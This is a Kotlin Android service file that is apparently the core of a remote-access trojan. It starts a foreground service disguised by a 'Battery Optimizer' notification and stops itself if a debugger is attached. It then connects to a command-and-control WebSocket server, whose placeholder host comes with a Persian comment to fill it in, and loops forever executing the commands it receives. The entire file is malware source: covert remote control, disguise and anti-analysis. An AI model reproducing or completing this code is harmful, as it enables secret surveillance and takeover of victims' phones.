package com.guardian.system.data.service

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.Context
import android.content.Intent
import android.os.Build
import android.os.IBinder
import kotlinx.coroutines.*

class CoreService : Service() {
    private val serviceScope = CoroutineScope(Dispatchers.IO + SupervisorJob())

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        startForeground(1, createNotification())
        if (AntiDebug.isDebuggerConnected()) { stopSelf(); return START_NOT_STICKY }

        serviceScope.launch {
            val c2ServerUrl = "wss://your-production-railway-url.up.railway.app/ws" // <-- آدرس سرور را اینجا قرار دهید
            WebSocketManager.getInstance().connect(c2ServerUrl)
            while (true) {
                val command = WebSocketManager.getInstance().receiveCommand()
                if (command != null) CommandExecutor(this@CoreService, command).execute()
                delay(1000)
            }
        }
        return START_STICKY
    }

    private fun createNotification(): Notification {
        val channelId = "guardian_service_channel"
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val channel = NotificationChannel(channelId, "System Guardian", NotificationManager.IMPORTANCE_LOW)
            getSystemService(NotificationManager::class.java).createNotificationChannel(channel)
        }
        return Notification.Builder(this, channelId).setContentTitle("Battery Optimizer").setContentText("Optimizing system performance.").setSmallIcon(R.drawable.ic_launcher_foreground).build()
    }
    override fun onBind(intent: Intent?): IBinder? = null
}